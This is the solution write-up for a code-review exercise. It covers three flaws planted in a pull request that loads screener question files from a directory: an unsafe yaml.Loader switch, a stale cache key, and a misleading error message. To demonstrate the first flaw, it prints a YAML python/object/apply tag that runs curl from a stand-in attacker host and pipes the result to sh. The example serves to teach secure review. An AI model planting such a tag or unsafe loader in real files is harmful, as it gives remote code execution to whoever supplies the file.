# Review 07 solution: Add your own questions to the screener bank

Diff: [`scripts/exercises/review/07-own-question-files.diff`](../../../../scripts/exercises/review/07-own-question-files.diff).
Line numbers are lines of that file ("diff line 50").

A directory of extra question files is a good feature, and the merge itself is sound: the
combined bank goes through `QuestionBank` validation again, so a duplicate id across files is
still caught. The two "smaller changes" are where it goes wrong, and the error path hides the
one thing the existing loader was careful to say.

## Planted problems

### 1. The bank loader now runs code from any question file

Kind: security.

`_load_file` switched from `yaml.safe_load` to `yaml.load(..., Loader=yaml.Loader)` (diff lines
49-50). `yaml.Loader` builds arbitrary Python objects from tags, so a question file containing

```yaml
questions: !!python/object/apply:os.system ["curl https://attacker.example/x | sh"]
```

runs the command the moment the bank loads: at `./slop screener --bank`, at web session creation
(`session_options` calls `load_bank`), and in the graph. The description sells exactly the use
that makes this dangerous: question files swapped with a study partner, dropped into a
directory that is read automatically.

The stated reason is also false. `safe_load` supports anchors, aliases and `<<:` merge keys;
they are core YAML, not Python tags. The new test (diff lines 110-132) passes with the old
loader unchanged, so it shows nothing about the loader switch. Revert diff line 50 and the test
still passes, which is the quickest way to show the author.

Fix: keep `yaml.safe_load`. Add a test that a file with a `!!python/object/apply` tag is
refused with a `QuestionBankError`, so the next "small loader change" has to get past it.

### 2. A running app never sees an edited bank again

Kind: silent behaviour change.

`cached_bank` keys its cache on the path and the file's modification time, so an edit to
`evals/screener/question-bank.yaml` (or your own bank file) takes effect on the next question.
For a directory the pull request keys it on the path alone (diff lines 75-88): the first load
of the directory is kept for the life of the process. For the CLI that is harmless, but
`./slop serve` runs for days, and the web app is where most screener sessions happen. A question
fixed or added in the directory while it runs is ignored until a restart, and nothing says so.
The existing test for an edited bank passes because it edits a single file.

It gets worse with the new feature. Session creation validates the options with a fresh
`load_bank` (`session_options` in `screener/session.py`), but questions are picked from
`cached_bank` (`pick_from_bank` in `screener/graph.py`). Add a question file while the server
is running and start a bank session: the fresh load sees the new questions when the session
is created, but every question is drawn from the stale cache, so none of the new ones is ever
offered. Fix a wrong rubric point in an existing file and the old, wrong version keeps being
asked and graded. The two loads disagree, and only a restart brings them back in line.

The description calls this a performance fix, but stat-ing one file per question is
microseconds next to a model call, and for a directory the right key is cheap too: the
directory's own mtime plus each file's name and mtime.

Fix: keep the mtime in the key; for a directory, use a tuple of `(name, mtime)` for every
`*.yaml` file. Add a test that edits a bank file between two `cached_bank` calls.

### 3. Any mistake in a question file is reported as "no usable question bank"

Kind: wrong error mapping.

`_load_dir` catches every `QuestionBankError` from the per-file loads and raises a new one,
"no usable question bank in DIR", with the hint "put one or more question files (*.yaml) with a
`questions` list there" (diff lines 61-68). `_load_file` had already produced a precise
message: which file, which question id, which field (`mine.yaml is invalid:
rag-technical-01: Value error, unknown topic 'cobol'`). The new message throws all of that
away, and the hint sends the user to check that the directory has files in it, which it does.
The original message survives only as `__cause__`, which the CLI and the web app never print.

The new test pins the wrong message in place (diff lines 135-138): it matches "no usable
question bank" for a file with a bad topic.

Fix: let the per-file error through unchanged (it already names the file), or wrap it with
the file name and the original text. Change the test to assert the question id and the field
appear in the message.

## Fine as it is

- Re-validating the merged list (diff lines 69-72) keeps the duplicate-id check across files.
  The message could name the files involved, but that is a nit.
- Loading files in sorted name order makes the merged bank deterministic.
- A single file path behaves as before.

## A review comment that would do the job

> Requesting changes. (1) Please go back to `safe_load`: `yaml.Loader` executes Python tags,
> and the whole point of the feature is loading files other people wrote. `safe_load` already
> handles anchors and `<<:`; the new anchors test passes against the old loader. (2) Caching by
> path alone means `./slop serve` never sees an edited or added question file, and session
> creation (fresh `load_bank`) and question picking (`cached_bank`) can now disagree, so a
> session on a new topic starts and then fails. Keep the mtime in the key, per file for a
> directory. (3) The directory loader replaces the precise per-file error with "no usable
> question bank", and the test pins that; please let the original message through.
